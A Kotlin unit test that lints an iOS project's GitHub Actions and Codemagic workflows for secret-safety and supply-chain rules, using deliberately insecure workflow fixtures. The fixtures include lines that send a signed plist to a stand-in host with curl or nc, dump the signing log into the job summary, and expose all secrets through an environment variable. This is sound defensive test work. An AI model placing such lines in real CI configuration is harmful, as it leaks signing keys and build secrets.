package app.lyrify

import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File

/**
 * The rules for the repo's workflows (lyrify-bench handoff/ios/design.md 10.1, T-I1-4), because the repo is public and
 * the sign job holds the friend's App Store Connect key: only `push` and `workflow_dispatch` triggers, every action pinned
 * to a commit, secrets only in a sign job that waits in the `testflight` environment, needs build, runs no repository
 * code, checks build's archive hash, logs every signing tool to a runner file, hands on nothing of that file or of a
 * tool's own log but Apple's code words, and checks the entitlements before the upload; no cache in build; build's
 * archive kept a day, and the launch test's result kept 14 days. Read as text, `#` comment lines left out, as
 * ProfileKeysTest reads the profile journeys, at whatever indent the file uses; a file it cannot read fails. A Codemagic
 * fallback's `codemagic.yaml` keeps build and sign apart (design.md 10.1).
 */
class WorkflowRulesTest {
    @Test
    fun `the workflows keep the public repo's rules`() {
        val dir = File("../.github/workflows")
        val files = dir.listFiles { file -> file.extension == "yml" || file.extension == "yaml" }.orEmpty().toList()
        assertTrue("ios.yml and ios-test.yml in ${dir.canonicalPath}", files.map { it.name }.containsAll(listOf("ios.yml", "ios-test.yml")))
        val codemagic = File("../codemagic.yaml").takeIf { it.isFile }
        val found = files.flatMap { file -> broken(file.readText()).map { "${file.name}: $it" } } +
            codemagic?.let { file -> codemagicRules(file.readText()).map { "${file.name}: $it" } }.orEmpty()
        assertEquals(emptyList<String>(), found)
    }

    @Test
    fun `a workflow that keeps the rules passes`() {
        assertEquals(emptyList<String>(), broken(GOOD))
    }

    @Test
    fun `a workflow indented by four spaces is read the same`() {
        assertEquals(listOf("trigger pull_request_target", "secret outside the sign job: build"), broken(FOUR))
    }

    @Test
    fun `a workflow with no trigger or job read fails`() {
        assertEquals(listOf("no triggers parsed", "no jobs parsed"), broken("on:\npermissions:\n  contents: read\njobs:\n"))
    }

    @Test
    fun `a codemagic file keeps build and sign apart`() {
        assertEquals(emptyList<String>(), codemagicRules(CODEMAGIC_GOOD))
        assertEquals(
            listOf(
                "trigger pull_request: ios-build",
                "secret in a workflow that builds: ios-build",
                "secret in a workflow that builds: ios-sign",
                "brew install",
            ),
            codemagicRules(CODEMAGIC_BAD),
        )
    }

    @Test
    fun `the scan finds what it bans`() {
        assertEquals(
            listOf(
                "trigger pull_request_target",
                "permissions beyond contents: read",
                "uses not pinned to a commit: actions/checkout@v4",
                "secret outside the sign job: build",
                "secret outside the sign job: test",
                "cache in build",
                "build's setup-gradle caches",
                "artifact upload not build's one-day archive: build",
                "artifact upload not build's one-day archive: sign",
                "artifact upload not build's one-day archive: test",
                "sign: no environment testflight",
                "sign: no needs build",
                "sign: checkout, Gradle, archive or cache",
                "sign: no SHA-256 check of build's archive",
                "sign: not checked before the upload: entitlements-read",
                "sign: not checked before the upload: extension-read",
                "sign: not checked before the upload: get-task-allow",
                "sign: not checked before the upload: extension-keychain",
                "sign: not checked before the upload: extension-get-task-allow",
                "sign: signing tool not logged to a file: keychain initialize",
                "sign: signing tool not logged to a file: app-store-connect publish --path \"\$ipa\"",
                "sign: signing tool not logged to a file: /usr/bin/codesign --force --sign - KJB.app",
                "sign: signing tool not logged to a file: codesign --display --entitlements signed.plist --xml KJB.app >> \"\$log\" 2>&1",
                "sign: an action besides download-artifact: actions/checkout",
                "sign: an action besides download-artifact: actions/upload-artifact",
                "sign: has outputs",
                "sign: a step on a condition, so maybe after a failure",
                "sign: writes to the summary, an output or a note",
                "sign: tee, or a shell or a tool that prints more",
                "sign: names the log: codesign --display --entitlements signed.plist --xml KJB.app >> \"\$log\" 2>&1",
                "sign: names the log: cat \"\$log\" | tee -a \"\$GITHUB_STEP_SUMMARY\"",
                "sign: a plist's value, or the team's or the profile's name: test \"\$(plutil -extract get-task-allow raw signed.plist)\" = false",
                "sign: sends something: curl -T signed.plist https://files.example",
                "jobs besides build and sign: test",
                "secret in run text",
                "brew install",
                "pip install without --require-hashes",
                "set -x",
                "shell -v or -x",
                "CODE_SIGNING_ALLOWED=NO",
            ),
            broken(BAD),
        )
    }

    @Test
    fun `nothing of the sign job's log or of the secrets' tools leaves the job`() {
        val steps = mapOf(
            "keychain add-certificates 2>&1 | tee -a \"\$log\"" to listOf(
                "sign: signing tool not logged to a file: keychain add-certificates 2>&1 | tee -a \"\$log\"",
                "sign: tee, or a shell or a tool that prints more",
                "sign: names the log: keychain add-certificates 2>&1 | tee -a \"\$log\"",
            ),
            // A line of its own for each word a rule looks for, which breaks that rule alone.
            *listOf(
                "cat \"\$RUNNER_TEMP/sign.log\"", "cat \"\$log\"", "cat \"\${log}\"", "cat /var/tmp/codemagic.log", "cat ~/Library/Logs/a.txt",
                "grep -oE '.*' \"\$log\" | sort -u", "grep -oE 'TeamIdentifier|Name' \"\$log\" | sort -u", "codes='.*'", "log=/dev/stdout", "echo a >> \"\$log\" 2>&1",
            ).map { it to listOf("sign: names the log: $it") }.toTypedArray(),
            *listOf("curl -T a https://files.example", "wget https://files.example", "nc files.example 80 < a", "scp a files.example:")
                .map { it to listOf("sign: sends something: $it") }.toTypedArray(),
            *listOf("keychain list", "app-store-connect profiles list", "codesign --display a", "security cms -D -i a", "xcodebuild -exportArchive", "codesign --display a >> \"\$out\" 2>&1")
                .map { it to listOf("sign: signing tool not logged to a file: $it") }.toTypedArray(),
            *listOf("echo a >> \"\$GITHUB_STEP_SUMMARY\"", "echo a >> \"\$GITHUB_OUTPUT\"", "echo a >> \"\$GITHUB_ENV\"", "echo '::notice::a'", "echo '::warning::a'", "echo '::error::a'", "echo '::debug::a'")
                .map { it to listOf("sign: writes to the summary, an output or a note") }.toTypedArray(),
            *listOf("echo a | tee b", "set -ev", "set -o verbose", "bash -ev a", "sh -ev a", "zsh -ev a", "a --verbose", "a -vv", "a --log-stream")
                .map { it to listOf("sign: tee, or a shell or a tool that prints more") }.toTypedArray(),
            *listOf(
                "plutil -p \"\$RUNNER_TEMP/profile.plist\"", "/usr/libexec/PlistBuddy -c Print a", "step a plutil -lint a; plutil -p a",
                "a=\$(plutil -extract Name raw a)", "echo \"\$team\"", "echo \"\${profile_name}\"",
                "echo \"\$prefix\"", "echo \"\$group\"", "echo \"\$notify_name\"", "echo \"\${profile_notify#*.}\"",
                "echo \$profile_app", "echo \"\${profile_app#*.}\"", "step \"\$profile_app\" test a = a",
            ).map { it to listOf("sign: a plist's value, or the team's or the profile's name: $it") }.toTypedArray(),
        )
        assertEquals(steps, steps.mapValues { broken("$GOOD\n      - run: ${it.key}") })
    }

    @Test
    fun `a step is logged only when the wrapper's own body sends it to the log`() {
        val write = "if \"\$@\" >> \"\$log\" 2>&1; then"
        val tools = GOOD.lines().map { it.trim() }.filter { Regex("""step .*(keychain|exportArchive|codesign|publish)""").containsMatchIn(it) }
        assertEquals(6, tools.size)
        val wrappers = listOf(
            GOOD.replace(write, "if \"\$@\"; then") + "\n          $write echo a; fi",
            GOOD.replace("exit 1", "\"\$@\""),
            GOOD.replace("exit 1", "\"\${@:1}\""),
            GOOD.replace("shift", "shift; command=(\"\$@\")").replace("exit 1", "eval \"\${command[*]}\""),
            "$GOOD\n          step() { \"\$@\"; }",
            "$GOOD\n          function step { \"\$@\"; }",
        )
        wrappers.forEach { text -> assertEquals(tools.map { "sign: signing tool not logged to a file: $it" }, broken(text).filterNot { "names the log" in it }) }
        // A line past the closing brace is not the wrapper's.
        assertEquals(emptyList<String>(), broken("$GOOD\n          \"\$@\""))
    }

    @Test
    fun `no step of the sign job uploads or runs on a condition or in a shell that prints its commands`() {
        val steps = mapOf(
            "- uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9\n        with:\n          path: sign.log" to listOf(
                "artifact upload not build's one-day archive: sign",
                "sign: an action besides download-artifact: actions/upload-artifact",
            ),
            "- if: failure()\n        run: echo a" to listOf("sign: a step on a condition, so maybe after a failure"),
            "- continue-on-error: true\n        run: echo a" to listOf("sign: a step on a condition, so maybe after a failure"),
            "- shell: bash -v {0}\n        run: echo a" to listOf("shell -v or -x"),
            "- run: echo a\n        shell: sh -ex {0}" to listOf("shell -v or -x"),
            "- run: echo a\n        shell: bash -o verbose {0}" to listOf("shell -v or -x"),
        )
        assertEquals(steps, steps.mapValues { broken("$GOOD\n      ${it.key}") })
        val defaults = "defaults:\n  run:\n    shell: bash -v {0}"
        assertEquals(listOf("shell -v or -x"), broken("$defaults\n$GOOD"))
        assertEquals(listOf("shell -v or -x"), broken(GOOD.replace("    environment: testflight", "    environment: testflight\n${defaults.prependIndent("    ")}")))
    }

    @Test
    fun `each check of KJB's and its extension's signature stands before the upload`() {
        val upload = "          step upload app-store-connect publish --path KJB.ipa"
        for (check in CHECKS) {
            val missing = listOf("sign: not checked before the upload: ${check.split(" ")[1]}")
            assertEquals(missing, broken(GOOD.replace("          $check\n", "")))
            assertEquals(missing, broken(GOOD.replace("          $check\n", "").replace(upload, "$upload\n          $check")))
        }
    }

    @Test
    fun `the sign job has no outputs`() {
        assertEquals(listOf("sign: has outputs"), broken(GOOD.replace("    environment: testflight", "    environment: testflight\n    outputs:\n      team: KJB")))
    }

    /** Every rule [text] breaks; a sign job is one named `sign` or one that names an environment. */
    private fun broken(text: String): List<String> {
        val code = codeOf(text)
        val lines = code.lines()
        val jobs = childrenOf(lines, "jobs").orEmpty()
        val signing = jobs.filter { (name, job) -> name == "sign" || ENVIRONMENT.containsMatchIn(job) }
        return buildList {
            val triggers = triggersOf(lines)
            if (triggers.isEmpty()) add("no triggers parsed")
            triggers.filter { it !in setOf("push", "workflow_dispatch") }.forEach { add("trigger $it") }
            if (jobs.isEmpty()) add("no jobs parsed")
            if (permissionBlocks(lines).any { block -> block.any { it !in setOf("contents: read", "{}") } } || lines.none { it == "permissions:" }) {
                add("permissions beyond contents: read")
            }
            USES.findAll(code).map { it.groupValues[1] }.filterNot { PINNED.matches(it) }.forEach { add("uses not pinned to a commit: $it") }
            jobs.filterKeys { it !in signing }.filterValues { SECRET.containsMatchIn(it) }.keys.forEach { add("secret outside the sign job: $it") }
            if (SECRET.containsMatchIn(lines.takeWhile { it.trim() != "jobs:" }.joinToString("\n"))) add("secret outside the sign job: top level")
            jobs["build"]?.let { build ->
                if (CACHE.containsMatchIn(build)) add("cache in build")
                if (stepsOf(build).any { "setup-gradle@" in it && !Regex("""cache-disabled:\s*true""").containsMatchIn(it) }) add("build's setup-gradle caches")
            }
            jobs.forEach { (name, job) ->
                stepsOf(job).filter { "actions/upload-artifact@" in it }.forEachIndexed { index, step ->
                    val archive = name == "build" && index == 0 && ".xcarchive.tar" in step && Regex("""retention-days:\s*1\s*$""", RegexOption.MULTILINE).containsMatchIn(step)
                    val launch = name == "test" && index == 0 &&
                        listOf("name: launch-test-xcresult", "path: \${{ runner.temp }}/LaunchTest.xcresult", "retention-days: 14")
                        .all { Regex("""^\s*${Regex.escape(it)}\s*$""", RegexOption.MULTILINE).containsMatchIn(step) }
                    if (!archive && !launch) add("artifact upload not build's one-day archive: $name")
                }
            }
            signing.forEach { (name, job) -> addAll(signRules(job).map { "$name: $it" }) }
            if (signing.isNotEmpty()) (jobs.keys - setOf("build", "sign")).takeIf { it.isNotEmpty() }?.let { add("jobs besides build and sign: ${it.joinToString()}") }
            if (jobs.values.flatMap { stepsOf(it) }.any { SECRET.containsMatchIn(runOf(it)) }) add("secret in run text")
            addAll(textRules(code))
        }
    }

    /** The sign job's own rules. */
    private fun signRules(job: String): List<String> = buildList {
        val run = stepsOf(job).joinToString("\n") { runOf(it) }
        if (!Regex("""(?m)^\s+environment:\s*testflight\s*$""").containsMatchIn(job)) add("no environment testflight")
        if (!Regex("""(?m)^\s+needs:\s*\[?\s*build\s*]?\s*$""").containsMatchIn(job)) add("no needs build")
        if (BUILDS.containsMatchIn(job) || CACHE.containsMatchIn(job)) add("checkout, Gradle, archive or cache")
        if ("needs.build.outputs.sha256" !in job || !Regex("""shasum -a 256 -c""").containsMatchIn(run)) add("no SHA-256 check of build's archive")
        val steps = run.lines().map { it.trim() }
        val checked = steps.take(steps.indexOfFirst { "app-store-connect publish" in it }.coerceAtLeast(0))
        CHECKS.filter { it !in checked }.forEach { add("not checked before the upload: ${it.split(" ")[1]}") }
        val logged = STEP.findAll(run).singleOrNull()?.value?.lines()?.map { it.trim() } == WRAPPER
        run.lines().map { it.trim() }.filter { TOOL.containsMatchIn(it) }
            .filterNot { logged && it.startsWith("step ") }
            .forEach { add("signing tool not logged to a file: $it") }
        USES.findAll(job).map { it.groupValues[1].substringBefore("@") }.filter { it != "actions/download-artifact" }.forEach { add("an action besides download-artifact: $it") }
        if (Regex("""(?m)^\s+outputs:""").containsMatchIn(job)) add("has outputs")
        if (stepsOf(job).any { Regex("""(?m)^\s+(- )?(if|continue-on-error):""").containsMatchIn(it) }) add("a step on a condition, so maybe after a failure")
        if (Regex("""GITHUB_(STEP_SUMMARY|OUTPUT|ENV)|::(notice|warning|error|debug)""").containsMatchIn(run)) add("writes to the summary, an output or a note")
        if (Regex("""\btee\b|\b(bash|sh|zsh|set)\s+-\w*v|\bverbose\b|(?m:(^|\s)-v+(\s|$))|--log-stream""").containsMatchIn(run)) add("tee, or a shell or a tool that prints more")
        run.lines().map { it.trim() }.filter { LOG.containsMatchIn(it) && it !in LOG_WRITTEN + LOG_READ }.forEach { add("names the log: $it") }
        run.lines().map { it.trim() }.filter { PLIST.containsMatchIn(it) && it !in PLIST_READ }.forEach { add("a plist's value, or the team's or the profile's name: $it") }
        run.lines().map { it.trim() }.filter { Regex("""\b(curl|wget|nc|scp)\b""").containsMatchIn(it) }.forEach { add("sends something: $it") }
    }

    /** A Codemagic fallback's `codemagic.yaml`: no pull request trigger, and no workflow both holds a secret and builds. */
    private fun codemagicRules(text: String): List<String> {
        val code = codeOf(text)
        val workflows = childrenOf(code.lines(), "workflows").orEmpty()
        return buildList {
            if (workflows.isEmpty()) add("no workflows parsed")
            workflows.forEach { (name, flow) ->
                Regex("""\bpull_request\w*""").findAll(flow).map { it.value }.distinct().forEach { add("trigger $it: $name") }
                val secret = Regex("""(?m)^\s+(groups|integrations|ios_signing|app_store_connect):""").containsMatchIn(flow)
                if (secret && (BUILDS.containsMatchIn(flow) || CACHE.containsMatchIn(flow))) add("secret in a workflow that builds: $name")
            }
            addAll(textRules(code))
        }
    }

    /** The rules that read the whole text, for any workflow file and for `codemagic.yaml`. */
    private fun textRules(code: String): List<String> = listOfNotNull(
        "brew install".takeIf { Regex("""\bbrew\s+install\b""").containsMatchIn(code) },
        "pip install without --require-hashes".takeIf { code.lines().any { Regex("""\bpip3?"?\s+install\b""").containsMatchIn(it) && "--require-hashes" !in it } },
        "set -x".takeIf { Regex("""\bset\s+-[A-Za-z]*x|\bxtrace\b|\bbash\s+-[A-Za-z]*x""").containsMatchIn(code) },
        "shell -v or -x".takeIf { Regex("""\bshell:.*(\s-[A-Za-z]*[vx]|\bverbose\b)""").containsMatchIn(code) },
        "CODE_SIGNING_ALLOWED=NO".takeIf { "CODE_SIGNING_ALLOWED=NO" in code },
    )

    /** `on:`'s keys, or its inline value. */
    private fun triggersOf(lines: List<String>): List<String> {
        val at = lines.indexOfFirst { Regex("""^['"]?on['"]?:""").containsMatchIn(it) }
        if (at < 0) return listOf("none")
        val inline = lines[at].substringAfter(":").trim()
        if (inline.isNotEmpty()) return inline.trim('[', ']').split(",").map { it.trim() }
        return childrenOf(lines, "on").orEmpty().keys.toList()
    }

    /** Each `permissions:` block's entries, at the top and in each job. */
    private fun permissionBlocks(lines: List<String>): List<List<String>> = lines.mapIndexedNotNull { index, line ->
        val key = Regex("""^(\s*)permissions:\s*(.*)$""").find(line) ?: return@mapIndexedNotNull null
        val indent = key.groupValues[1].length
        key.groupValues[2].takeIf { it.isNotEmpty() }?.let { return@mapIndexedNotNull listOf(it) }
        lines.drop(index + 1).takeWhile { it.isBlank() || it.indentOf() > indent }.filter { it.isNotBlank() }.map { it.trim() }
    }

    /**
     * The text of each key under the top-level [key] (`on`, `jobs`, `workflows`), at the indent of its first line, so a
     * file indented by two, four or any spaces reads the same; null when the file has no such key.
     */
    private fun childrenOf(lines: List<String>, key: String): Map<String, String>? {
        val at = lines.indexOfFirst { Regex("""^['"]?$key['"]?:\s*$""").matches(it) }
        if (at < 0) return null
        val body = lines.drop(at + 1).takeWhile { it.isBlank() || it.indentOf() > 0 }
        val indent = body.firstOrNull { it.isNotBlank() }?.indentOf() ?: return emptyMap()
        val children = linkedMapOf<String, MutableList<String>>()
        body.forEach { line ->
            val name = Regex("""^ {$indent}([A-Za-z0-9_-]+):(\s.*)?$""").find(line)?.groupValues?.get(1)
            if (name != null) children[name] = mutableListOf() else children.values.lastOrNull()?.add(line)
        }
        return children.mapValues { it.value.joinToString("\n") }
    }

    /** A job's steps, each from its `- ` to the next at the same indent. */
    private fun stepsOf(job: String): List<String> {
        val lines = job.lines().dropWhile { !Regex("""^\s+steps:\s*$""").matches(it) }.drop(1)
        val indent = lines.firstOrNull { it.trim().startsWith("- ") }?.indentOf() ?: return emptyList()
        val steps = mutableListOf<MutableList<String>>()
        lines.forEach { line ->
            if (line.isNotBlank() && line.indentOf() < indent) return@forEach
            if (line.indentOf() == indent && line.trim().startsWith("- ")) steps += mutableListOf(line) else steps.lastOrNull()?.add(line)
        }
        return steps.map { it.joinToString("\n") }
    }

    /** A step's `run:` text: its inline value, or the block under it. */
    private fun runOf(step: String): String {
        val lines = step.lines()
        val at = lines.indexOfFirst { Regex("""^\s*(- )?run:""").containsMatchIn(it) }
        if (at < 0) return ""
        val value = lines[at].substringAfter("run:").trim()
        if (!Regex("""^[|>][-+]?$""").matches(value)) return value
        val indent = lines[at].indexOf("run:")
        return lines.drop(at + 1).takeWhile { it.isBlank() || it.indentOf() > indent }.joinToString("\n")
    }

    private fun String.indentOf(): Int = length - trimStart().length

    /** [text] without its `#` comment lines. */
    private fun codeOf(text: String): String = text.lines().filterNot { it.trim().startsWith("#") }.joinToString("\n")

    private companion object {
        val USES = Regex("""(?m)^\s*(?:- )?uses:\s*['"]?([^\s'"#]+)""")
        val PINNED = Regex("""[^@\s]+@[0-9a-f]{40}""")
        /** `secrets.X`, `secrets['X']`, `toJSON(secrets)` or `secrets: inherit`. */
        val SECRET = Regex("""\bsecrets\b""")
        val ENVIRONMENT = Regex("""(?m)^\s+environment:""")
        val CACHE = Regex("""actions/cache@|(?m)^\s+(- )?cache:""")
        val BUILDS = Regex("""actions/checkout@|gradlew|gradle/actions|xcodebuild\s+archive""")
        /** A signing tool run as a command, bare, by path or quoted, not inside a plist's `<string>` text. */
        val TOOL = Regex("""(?:^|[\s;&|("'/])(app-store-connect|keychain|codesign|security)\b|xcodebuild\s+-exportArchive""")

        /** The sign job's wrapper to its closing brace, defined once and with [WRAPPER]'s lines. */
        val STEP = Regex("""(\bstep\s*\(\)|\bfunction\s+step\b)[\s\S]*?(\n\s*\}|\z)""")

        /** A line that names the sign job's log or a tool's own, or sets the log or the code words; [LOG_WRITTEN] are the two that write it. */
        val LOG = Regex("""\$\{?log\b|\blog\+?=|\bcodes\b|sign\.log|codemagic\S*\.log|Library/Logs""")
        val LOG_WRITTEN = listOf("log=\"\$RUNNER_TEMP/sign.log\"", "if \"\$@\" >> \"\$log\" 2>&1; then")

        /** The lines that search Apple's code words out of the log, as ios.yml has them: a new word is a change in both. */
        val LOG_READ = listOf(
            """grep -oE 'ITMS-[0-9]+|errSec[A-Za-z]+|Domain=[A-Za-z.]+ Code=-?[0-9]+|\*\* [A-Z ]+ FAILED \*\*' "${'$'}log" | sort -u""",
            """codes='ENTITY_ERROR|ENTITY_INVALID|ENTITY_UNPROCESSABLE|STATE_ERROR|PARAMETER_ERROR|PATH_ERROR|FORBIDDEN|FORBIDDEN_ERROR|NOT_AUTHORIZED|NOT_FOUND|METHOD_NOT_ALLOWED|CONFLICT|RATE_LIMIT_EXCEEDED|UNEXPECTED_ERROR|INTERNAL_ERROR'""",
            """grep -oE "['\"](${'$'}codes)(\.[A-Z_]+)*['\"]" "${'$'}log" | tr -d "'\"" | sort -u""",
        )

        /** The wrapper as ios.yml has it, without its comment: a change is one in both. */
        val WRAPPER = listOf("step() {", "name=\$1", "shift", LOG_WRITTEN.last(), "echo \"\$name: pass\"", "else", "echo \"\$name: fail (\$?)\"") + LOG_READ + listOf("exit 1", "fi", "}")

        /**
         * A line that reads a plist, or names the team or the profile, and the ones ios.yml has: into /dev/null, a variable,
         * a file, `test`'s arguments or, through the wrapper, the log.
         */
        val PLIST = Regex("""\b(plutil|PlistBuddy)\b|\$\{?(team|prefix|group|profile_name|profile_app|profile_notify|notify_name)\b""")
        val PLIST_READ = listOf(
            """if plutil -lint -s "${'$'}config" > /dev/null 2>&1; then echo "firebase config: pass"; else echo "firebase config: fail"; exit 1; fi""",
            """profile_app=${'$'}(plutil -extract Entitlements.application-identifier raw "${'$'}RUNNER_TEMP/profile.plist" 2>/dev/null || echo absent)""",
            """step profile-app test "${'$'}{profile_app#*.}" = app.lyrify.kjb""",
            """profile_name=${'$'}(plutil -extract Name raw "${'$'}RUNNER_TEMP/profile.plist")""",
            """team=${'$'}(plutil -extract TeamIdentifier.0 raw "${'$'}RUNNER_TEMP/profile.plist")""",
            """<key>teamID</key><string>${'$'}team</string>""",
            """step aps-environment test "${'$'}(plutil -extract aps-environment raw "${'$'}signed" 2>/dev/null)" = production""",
            """step associated-domains test "${'$'}(/usr/libexec/PlistBuddy -c 'Print :com.apple.developer.associated-domains' "${'$'}signed" 2>/dev/null | grep -c applinks:)" = 2""",
            """step get-task-allow test "${'$'}(plutil -extract get-task-allow raw "${'$'}signed" 2>/dev/null || echo absent)" != true""",
            """case "${'$'}(plutil -extract Entitlements.application-identifier raw "${'$'}RUNNER_TEMP/found.plist" 2>/dev/null)" in""",
            """profile_notify=${'$'}(plutil -extract Entitlements.application-identifier raw "${'$'}RUNNER_TEMP/profile-notify.plist" 2>/dev/null || echo absent)""",
            """step profile-notify test "${'$'}{profile_notify#*.}" = app.lyrify.kjb.notify""",
            """notify_name=${'$'}(plutil -extract Name raw "${'$'}RUNNER_TEMP/profile-notify.plist")""",
            """<array><string>${'$'}profile_app</string></array>""",
            """<dict><key>app.lyrify.kjb</key><string>${'$'}profile_name</string><key>app.lyrify.kjb.notify</key><string>${'$'}notify_name</string></dict>""",
            """step extension-keychain test "${'$'}(plutil -extract keychain-access-groups json -o - "${'$'}RUNNER_TEMP/signed-notify.plist" 2>/dev/null)" = "[\"${'$'}profile_app\"]"""",
            """step extension-get-task-allow test "${'$'}(plutil -extract get-task-allow raw "${'$'}RUNNER_TEMP/signed-notify.plist" 2>/dev/null || echo absent)" != true""",
            """step export-compliance plutil -extract ITSAppUsesNonExemptEncryption raw "${'$'}app/Info.plist"""",
        )

        /** The signatures of KJB and of its extension read and compared, as ios.yml has them, each by its own name. */
        val CHECKS = listOf(
            """step entitlements-read codesign --display --entitlements "${'$'}RUNNER_TEMP/signed.plist" --xml "${'$'}app"""",
            """step extension-read codesign --display --entitlements "${'$'}RUNNER_TEMP/signed-notify.plist" --xml "${'$'}app/PlugIns/KJBNotify.appex"""",
        ) + PLIST_READ.filter { Regex("""step (extension-)?(get-task-allow|keychain) .*""").matches(it) }

        val GOOD = """
            |on:
            |  push:
            |    branches: ['ios/spike']
            |  workflow_dispatch:
            |permissions:
            |  contents: read
            |jobs:
            |  build:
            |    outputs:
            |      sha256: ${'$'}{{ steps.pack.outputs.sha256 }}
            |    steps:
            |      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
            |      - uses: gradle/actions/setup-gradle@8da46b539cd8fe6ab27ca75128919a18d757604c # v6.4.1
            |        with:
            |          cache-disabled: true
            |      - run: xcodebuild archive CODE_SIGN_IDENTITY=-
            |      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
            |        with:
            |          path: KJB.xcarchive.tar
            |          retention-days: 1
            |  sign:
            |    needs: build
            |    environment: testflight
            |    permissions: {}
            |    steps:
            |      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2
            |      - env:
            |          EXPECTED: ${'$'}{{ needs.build.outputs.sha256 }}
            |        run: echo "${'$'}EXPECTED  KJB.xcarchive.tar" | shasum -a 256 -c -
            |      - env:
            |          KEY: ${'$'}{{ secrets.ASC_PRIVATE_KEY }}
            |        run: |
            |          log="${'$'}RUNNER_TEMP/sign.log"
            ${WRAPPER.joinToString("\n") { "|          $it" }}
            |          step keychain keychain initialize
            |          echo '<key>method</key><string>app-store-connect</string>' > export.plist
            |          step export xcodebuild -exportArchive -archivePath KJB.xcarchive
            ${CHECKS.joinToString("\n") { "|          $it" }}
            |          step upload app-store-connect publish --path KJB.ipa
        """.trimMargin()

        val BAD = """
            |on:
            |  push:
            |  pull_request_target:
            |permissions:
            |  contents: write
            |jobs:
            |  build:
            |    env:
            |      TOKEN: ${'$'}{{ secrets.GITHUB_TOKEN }}
            |    steps:
            |      - uses: actions/checkout@v4
            |      - uses: gradle/actions/setup-gradle@8da46b539cd8fe6ab27ca75128919a18d757604c
            |      - uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9
            |      - run: |
            |          brew install xcodegen
            |          pip install codemagic-cli-tools
            |          set -ex
            |          xcodebuild archive CODE_SIGNING_ALLOWED=NO
            |      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9
            |        with:
            |          path: KJB.xcarchive.tar
            |          retention-days: 7
            |  sign:
            |    permissions: {}
            |    outputs:
            |      team: KJB
            |    steps:
            |      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
            |      - run: |
            |          echo "${'$'}{{ secrets.ASC_PRIVATE_KEY }}" > key.p8
            |          keychain initialize
            |          app-store-connect publish --path "${'$'}ipa"
            |          /usr/bin/codesign --force --sign - KJB.app
            |          codesign --display --entitlements signed.plist --xml KJB.app >> "${'$'}log" 2>&1
            |          test "${'$'}(plutil -extract get-task-allow raw signed.plist)" = false
            |      - if: failure()
            |        shell: bash -v {0}
            |        run: |
            |          cat "${'$'}log" | tee -a "${'$'}GITHUB_STEP_SUMMARY"
            |          curl -T signed.plist https://files.example
            |      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9
            |  test:
            |    env:
            |      ALL: ${'$'}{{ toJSON(secrets) }}
            |    steps:
            |      - run: echo test
            |      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9
            |        with:
            |          name: launch-test-xcresult
            |          path: ${'$'}{{ runner.temp }}/LaunchTest.xcresult
            |          retention-days: 14
            |      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9
            |        with:
            |          name: launch-test-xcresult
            |          path: ${'$'}{{ runner.temp }}/Other.xcresult
            |          retention-days: 14
        """.trimMargin()

        /** Legal YAML that GitHub accepts, indented by four spaces. */
        val FOUR = """
            |on:
            |    push:
            |    pull_request_target:
            |permissions:
            |    contents: read
            |jobs:
            |    build:
            |        steps:
            |            - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
            |            - env:
            |                  TOKEN: ${'$'}{{ secrets.ASC_PRIVATE_KEY }}
            |              run: echo build
        """.trimMargin()

        val CODEMAGIC_GOOD = """
            |workflows:
            |    ios-build:
            |        triggering:
            |            events:
            |                - push
            |                - tag
            |        scripts:
            |            - name: Archive
            |              script: xcodebuild archive CODE_SIGN_IDENTITY=-
            |    ios-sign:
            |        integrations:
            |            app_store_connect: KJB key
            |        scripts:
            |            - name: Upload
            |              script: app-store-connect publish --path KJB.ipa
        """.trimMargin()

        val CODEMAGIC_BAD = """
            |workflows:
            |  ios-build:
            |    environment:
            |      groups:
            |        - app_store_credentials
            |    triggering:
            |      events:
            |        - push
            |        - pull_request
            |    scripts:
            |      - script: |
            |          brew install xcodegen
            |          ./gradlew :shared-ui:embedAndSignAppleFrameworkForXcode
            |  ios-sign:
            |    environment:
            |      ios_signing:
            |        distribution_type: app_store
            |    cache:
            |      cache_paths:
            |        - ~/.gradle
            |    scripts:
            |      - script: app-store-connect publish
        """.trimMargin()
    }
}
